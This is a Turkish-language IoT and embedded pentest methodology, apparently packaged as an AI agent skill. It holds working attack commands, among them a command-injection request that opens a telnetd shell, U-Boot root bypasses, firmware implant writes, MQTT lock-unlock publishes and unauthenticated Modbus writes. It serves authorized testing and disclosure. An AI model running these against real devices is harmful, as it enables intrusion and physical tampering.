---
name: offensive-iot
description: "IoT ve gömülü cihaz güvenlik testi metodolojisi. Donanım keşfi (UART, JTAG, SWD, SPI flash, I2C EEPROM, eMMC chip-off), firmware temini (satıcı portalları, OTA yakalama, flash dökümü, binwalk çıkartma), firmware analizi (dosya sistemi mount, ikili değerlendirme, kod içine gömülü sırlar, varsayılan kimlik bilgisi keşfi), bootloader saldırıları (U-Boot console, secure-boot bypass, hata enjeksiyonu), gömülü Linux/RTOS'ta runtime saldırıları (busybox CVE'leri, MTD yazmaları, /dev/mem), kablosuz protokol saldırıları (Zigbee, BLE, Z-Wave, LoRaWAN, Thread/Matter, sub-GHz), MQTT/CoAP/Modbus/BACnet/OPC-UA sömürüsü, mobil eşlik uygulaması analizi, bulut-IoT API kötüye kullanımı ve yan kanal / glitching temelleri. IoT pentest, akıllı ev değerlendirmesi, ICS/OT testi veya gömülü zafiyet araştırması için kullan."
---

# IoT ve Gömülü -- Saldırgan Test Metodolojisi

## Hızlı İş Akışı

1. **Cihazı fiziksel olarak keşfet** -- SoC, flash, hata ayıklama arayüzleri, telsizleri belirle
2. **Firmware'i al** -- satıcı indirme, OTA yakalama, donanım dökümü veya chip-off
3. **Paketini çöz ve analiz et** -- dosya sistemleri, servisler, sırlar, varsayılan kimlik bilgileri, zayıf bileşenler
4. **Runtime erişimi kur** -- UART shell, telnet/SSH varsayılan kimlik bilgileri, exploit zinciri
5. **İlerle** -- eşlik uygulamasına, bulut API'sine, mesh/kablosuz üzerinden komşu cihazlara

---

## Donanım Keşfi

### PCB İncelemesi

- **SoC'yi** işaretçilerden tanı (Realtek, Mediatek, Espressif, Broadcom, Allwinner, NXP, STM32 vb.)
- **Flash'i** tanı (8-pim SOIC = SPI NOR; BGA = eMMC; TSOP = NAND)
- **Hata ayıklama başlıklarını** bul: TX/RX/GND/VCC uçları (UART), 4-10 pim (JTAG), 4 pim (SWD)
- `TX`, `RX`, `TCK`, `TMS`, `TDO`, `TDI`, `RST`, `BOOT` etiketli test noktalarını bul

### Araçlar

| Araç | Kullanım |
|------|----------|
| Multimetre | Bağlanmadan önce GND, VCC hatlarını belirle |
| Logic analyzer (Saleae, DSLogic) | UART baud, SPI clock bul, protokolleri tanı |
| USB-UART (FT232, CP2102) | UART console |
| Bus Pirate / Glasgow | UART, SPI, I2C, JTAG genel amaçlı |
| J-Link / Black Magic Probe | JTAG / SWD MCU hata ayıklama |
| CH341A programlayıcı | Ucuz SPI flash dumper |
| XGecu T48 | Modern evrensel programlayıcı (NAND/eMMC/SPI) |
| ChipQuik / sıcak hava | Chip-off lehim sökme |

### UART Keşfi

```bash
# Find baud rate
for b in 9600 19200 38400 57600 115200 230400 460800 921600; do
  echo "=== $b ==="
  timeout 5 minicom -b $b -D /dev/ttyUSB0 -C uart_$b.log
done
grep -l -E "U-Boot|Linux|Bootloader|console|login" uart_*.log
```

Şunlara bak: U-Boot console (genellikle `Hit any key` sayacı), Linux init mesajları,
console'da root shell, login istemi.

### Bootloader Console Sıçraması

```
# At U-Boot countdown, mash space or key listed
Hit any key to stop autoboot:  0
=> printenv                   # full env, often includes boot args
=> setenv bootargs ${bootargs} init=/bin/sh
=> boot                       # Linux comes up to root shell, no login
```

U-Boot kilitliyse şunları dene:
- `CONFIG_DELAY_AUTOBOOT_KEYED` anahtar kelimesi (satıcıya özgü)
- `Ctrl+C` / `Ctrl+B` / belirli sihirli diziler
- U-Boot sürüm kontrolünü / imza kontrolünü glitch et (Hata Enjeksiyonu bölümüne bak)

---

## Flash Dökümü

### SPI NOR (çok yaygın tüketici IoT)

```bash
# In-circuit dump (hold SoC in reset to avoid bus contention)
flashrom -p ch341a_spi -r firmware.bin

# Verify
file firmware.bin && binwalk firmware.bin
```

SoC direnirse: SPI çipini lehimden çıkarır, sokette döküm alır, tekrar lehimler.

### eMMC / NAND

eMMC önce lehimden çıkarılır sonra okunur: BGA-153/169 -> SD adaptörü (ucuz), USB SD
okuyucu kullan.

NAND bit-flip ve ECC işleme gerektirir -- çıkartma sonrası `nanddump`/`yaffshiv`/`ubireader`.

### OTA Yakalama

Birçok cihaz firmware'i HTTP(S) üzerinden çeker. Cihaza MITM uygula:

```bash
# Captive AP + transparent proxy
sudo create_ap wlan0 eth0 IoTLab
mitmproxy --mode transparent --showhost --ssl-insecure
# Or for non-SNI / pinning, use bettercap with custom DNS
```

URL'yi yakala, doğrudan indir, parçala.

---

## Firmware Analizi

### İlk Değerlendirme

```bash
binwalk -Me firmware.bin           # Extract recursively
binwalk -E firmware.bin            # Entropy plot — flat = encrypted/compressed
strings firmware.bin | grep -iE "(passwd|key|token|admin|http|ssid)"
```

### Dosya Sistemi Mount Etme

```bash
# SquashFS (most consumer Linux IoT)
unsquashfs -d rootfs squashfs.bin

# JFFS2 / UBIFS (NAND-backed)
jefferson jffs2.bin -d rootfs
ubireader_extract_files ubi.bin -o rootfs
```

### Gömülü Linux'ta Hızlı Kazanım

```bash
# Hardcoded credentials and keys
grep -RIE "(BEGIN (RSA |DSA |EC )?PRIVATE KEY|api[_-]?key|secret|token|passwd|root:[^*])" rootfs/
find rootfs -name "*.pem" -o -name "*.key" -o -name "shadow"

# Telnet/SSH default creds
cat rootfs/etc/passwd rootfs/etc/shadow
grep -r "telnetd" rootfs/etc/init.d
grep -r "dropbear\|sshd" rootfs/

# Setuid binaries
find rootfs -perm -4000 -type f

# Vulnerable busybox / dropbear / openssl versions
rootfs/bin/busybox 2>&1 | head -1
strings rootfs/sbin/dropbear | grep "Dropbear v"
strings rootfs/usr/lib/libssl* | grep "OpenSSL "

# Web admin: lighttpd / mini_httpd / boa / GoAhead — known CVE goldmine
find rootfs -name "lighttpd*" -o -name "boa" -o -name "goahead" -o -name "mini_httpd"
```

### CGI / Web Yönetim Paneli Denetimi

GoAhead, Boa, mini_httpd -- terk edilmiş kod tabanları, her yanı CGI parametresinde komut
injection.

```bash
# Disassemble a CGI
file rootfs/www/cgi-bin/setup.cgi
# Often plain ELF MIPS/ARM — analyze in Ghidra
ghidra-headlessAnalyzer -import rootfs/www/cgi-bin/setup.cgi
```

Yaygın desenler:
- Birleştirilmiş sorgu dizesi argümanlarıyla `system()` / `popen()`
- `sprintf` sonra `system` -- kolay komut injection
- Kimlik kontrolünün çerezin düz metin dosyayla karşılaştırılması (kilitlenme / tekrar)

---

## Runtime Sömürüsü

### Console / Telnet Varsayılan Kimlik Bilgileri

(Cihaz sınıfına göre) şunları dene: `admin/admin`, `root/root`, `root/<boş>`,
`admin/password`, `support/support`, `cisco/cisco`, satıcı markası kullanıcı/şifre. **Her
zaman `root/<serial>` dene** -- birçok satıcı cihaz başına varsayılan kullanır.

### Web Yönetimi Komut Injection

```http
POST /goform/setSysAdm
Cookie: SESSIONID=...
admin_user=admin&admin_pwd=password;telnetd -l /bin/sh -p 4444;
```

### MTD Yazmaları (runtime'dan yeniden flash)

Root shell'in varsa:

```bash
cat /proc/mtd          # list partitions
mtd_debug erase /dev/mtd2 0 0x10000
mtd_debug write /dev/mtd2 0 0x10000 implant.bin
```

### /dev/mem

`CONFIG_STRICT_DEVMEM` olmayan eski kernel'lerde `/dev/mem` fiziksel belleğe okuma/yazmadır
-- herhangi bir root bağlamından tam sistem ele geçirme.

---

## Bootloader / Secure Boot Saldırıları

### U-Boot Hızlı Bypass'ları

- `setenv bootargs ${bootargs} init=/bin/sh`
- `setenv preboot 'echo 1 > /sys/...'` (kernel öncesi komut çalıştırır)
- `tftpboot` -- saldırgan kernelini ağdan yükle
- `bootm` ile UART üzerinden `loadb` ile yüklediğin bellek ikâmetli imaj

### Secure Boot

Modern cihazlar imzalı bootloader / kernel doğrular. Bypass yolları:

- **Geri sürüm**: bilinen kernel seviyesi CVE'li eski imzalı imaj flash et
- **Rollback bypass**: anti-rollback sigortası patlatılmamış -> eski imzalıyı flash et
- **Anahtar çıkartma**: satıcı araçlarıyla OTP / sigorta içeriğini dök, imzalama anahtarını al
- **Hata enjeksiyonu**: imza kontrol talimatını glitch et (aşağıda)

### Hata Enjeksiyonu (Voltaj / Clock Glitching)

```
Tools: ChipWhisperer-Lite/Husky, PicoEMP, custom MOSFET crowbar
Target: NAND/eMMC bootrom signature check, U-Boot env-protection check, OTP read
Procedure:
  1. Locate target instruction window via UART timing or power trace
  2. Apply glitch (V drop / EM pulse) at that offset
  3. Sweep delay and width; success = corrupted check, accepted unsigned image
```

---

## RTOS Hedefleri

| RTOS | Notlar |
|------|--------|
| FreeRTOS | Tek ikilidir, MMU yok genellikle -> stack overflow -> doğrudan RIP kontrolü |
| Zephyr | MMU/MPU isteğe bağlı; izolasyonun gerçekten açık olduğunu doğrula |
| ThreadX | Şimdi Microsoft, çoğunlukla kapalı |
| MicroEJ / Mbed OS | Java/C karışımı -- tip kafası karışıklığı ve JNI köprüleri |
| ESP-IDF (Espressif) | Wi-Fi/BLE stack'leri, OTA zinciri, secure boot v2 |
| QNX | Eski sürümler: seri üzeri pdebug shell = root |

### MCU Tersine Mühendislik

```bash
# Read protected MCU via SWD / JTAG (if RDP not set)
openocd -f interface/jlink.cfg -f target/stm32f4x.cfg \
  -c "init; halt; flash read_bank 0 fw.bin 0 0x100000; exit"

# SAM-BA on Atmel SAM
sam-ba -p \\.\COM3 -d at91sam7s256 -a "read_flash(0,0x40000,fw.bin)"

# Ghidra / Binary Ninja with appropriate processor module (ARM Cortex-M, ESP32 Xtensa, AVR, MSP430)
```

---

## Kablosuz Protokoller

### Bluetooth Low Energy (BLE)

```bash
# Discover and enumerate
bettercap -eval "ble.recon on; events.show 60; ble.show"

# GATT introspection
gatttool -b AA:BB:CC:DD:EE:FF -I
> connect
> primary
> char-desc
> char-read-uuid <uuid>
> char-write-req <handle> <hex>
```

Saldırı yüzeyi: kimlik doğrulama olmadan characteristic yazma, eşleşme düşürme ("Just Works"
zorlanmış), oturum anahtarı yeniden kullanımı, uygulama tarafındaki eksik TLS eşdeğeri.

### Zigbee / Thread / Matter

```bash
# Sniff with TI CC2531 / CC2540 / Sonoff Zigbee Dongle E
zbstumbler -i 0
zbdump -c 11 -w zigbee.pcap

# KillerBee — replay, scapy-dot15d4 for fuzzing
zbreplay -f zigbee.pcap -i 0
```

Touchlink eşleştirme: sahadaki bilinen transport anahtarı (`0x9F559A553B7A6B2C...`) --
birçok tüketici cihazı yakındaki herhangi bir telsizden Touchlink eşleştirmeyi kabul eder.

### Z-Wave

S0 güvenliği sabit network-key türetmesine dayalıdır; S2 bunu düzeltir. Eski lambalar /
kilitler hâlâ S0'da `Z-Force` / `EZ-Wave` ile asılabilir.

### LoRaWAN

- ABP hazırlı cihazlar: anahtarlar bir kez flash edildi, hiç döndürülmedi
- Frame sayaçları sıfırlanmışsa join-request tekrarı
- Analiz için `LoRaPWN`, `ChirpStack`

### Sub-GHz (433 / 868 / 915 MHz)

```bash
# HackRF / RTL-SDR
rtl_433 -f 433.92M -A   # auto-decoder for many devices
gqrx                     # interactive

# Capture, analyze in Inspectrum, replay with hackrf_transfer
```

Hedefler: garaj kapıları (KeeLoq rolling-code analizi), akıllı prizler
(kısa kod = kolay tekrar), lastik basıncı monitörleri (TPMS taklidi), endüstriyel telemetri.

---

## ICS / OT Protokolleri

### Modbus

```python
from pymodbus.client import ModbusTcpClient
c = ModbusTcpClient('10.0.0.5', port=502)
c.read_holding_registers(0, count=20, slave=1)
c.write_register(40, 1, slave=1)    # No auth in the protocol
```

### BACnet (Bina Otomasyonu)

```bash
# UDP/47808
bacnet-stack/who-is 10.0.0.0/24
# Read property without auth in many deployments
```

### OPC-UA

Modern OPC-UA güvenlik profillere sahip; birçok dağıtım uyumluluk için `None` kullanır. Test:
- Adres uzayının anonim göğüslenmesi (bilgi ifşası)
- Zayıf kimlik bilgileriyle kullanıcı adı/şifre uçları
- Sertifika tabanlı ama öz-imzalı kabul eden dağıtım

### S7 (Siemens)

Snap7 kitaplığı; PLC start/stop, DB okuma/yazma komutları tarihsel olarak doğrulanmamış.
Stuxnet'in saldırı yüzeyi.

---

## MQTT / CoAP

### MQTT Anonim Abonelik

```bash
mosquitto_sub -h target.broker -t '#' -v
# # = wildcard, prints every retained message → secrets, sensor data, control topics
mosquitto_pub -h target.broker -t cmd/lock/+/unlock -m '1'
```

Birçok bulut broker'i topic ACL'yi varsayılan olarak kısıtlamaz -- boş kimlik bilgileriyle
bağlan, `#` abone ol, cihaz komutlarını tekrarl et.

### CoAP

```bash
coap-client -m get coap://device/.well-known/core
coap-client -m put coap://device/relay/0 -e '1'
```

DTLS sık yan yapılandırılmıştır (firmware'de PSK, rotasyon yok).

---

## Eşlik Mobil Uygulaması / Bulut API

Bugün IoT zafiyetlerinin çoğu cihazın kendinde değil, **bulut + eşlik uygulaması çiftinde**.

```bash
# Decompile Android companion
apktool d Vendor.apk -o app
jadx -d app_src Vendor.apk

# Look for: API base URL, signing keys, MQTT broker creds, device-claim flow
grep -rE "(api\.vendor|broker|amazonaws|azure|firebase|s3\.)" app_src/

# Patch SSL pinning (frida)
frida -U -l ssl-pin-bypass.js -f com.vendor.app
```

Bulut API'sini şunlar için test et:
- Tamamen seri numarasıyla cihaz talebi (yol ortasındaki cihazları çal)
- `/devices/<id>` uçlarında IDOR
- Kimlik doğrulama olmadan canlı akış URL'leri (RTSP / WebRTC tokenları)
- Saldırgan yüklenen blobları kabul eden imzalama uçları (nadir ama yıkıcı)

---

## Cihazlar Arası İlerleme

- LAN'da bir cihazı ele geçir -> ARP/DHCP zehirlenmesiyle komşulara ilerle
- Mesh protokolü köprüleri (Zigbee koordinatörü, Z-Wave hub) -> komşu cihaz kontrolü
- BLE central rol takası -> meşru hub gibi doğrudan çevre birimleriyle konuş
- Bulut hesabı ele geçirme -> hesaba bağlı tüm cihazlar aynı anda

---

## Raporlama Kancaları

Her bulgu için şunu kaydet:
- **Etkilenen kapsam**: model, firmware sürümü, bölge, biliniyorsa seri numarası aralığı
- **Yeniden üretici**: fiziksel veya uzak, sömürüye kadar geçen süre
- **Ön koşullar**: fiziksel erişim? aynı ağ? doğrulanmış bulut hesabı?
- **Son koşullar**: kalıcı? cihaz ötesi? bulut tarafı?
- **Satıcı ifşa yolu**: PSIRT kişi, ICS-CERT, CVE numaralandırma için MITRE

---

## Angajma Checklist

```
[ ] Photo PCB top + bottom; identify SoC, flash, radios
[ ] Try UART at common bauds; capture boot log
[ ] Pull SPI flash; binwalk -Me; identify rootfs
[ ] Static review: creds, keys, vuln versions, CGI
[ ] Boot the device; map services on ports
[ ] Try default creds, web/CGI command injection
[ ] Capture OTA traffic; analyze update flow
[ ] Pair with companion app; intercept all traffic with TLS-bypass
[ ] Map cloud API surface; test IDOR and device-claim
[ ] For each radio: passive sniff, active probe, replay
[ ] Document CVE-eligible findings; coordinate vendor disclosure
```

---

## Temel Referanslar

- MITRE ATT&CK for ICS -- TA0108 (Initial Access), TA0104 (Execution)
- OWASP ISVS / IoT Top 10
- Embedded Security CTF (microcorruption.com) -- MCU sömürü pratiği
- IoT Hackers Handbook (Aditya Gupta) -- kanonik metodoloji
- CISA ICS-CERT danışma akışı
- Kaynak: https://github.com/SnailSploit/offensive-checklist/blob/main/iot-embedded.md
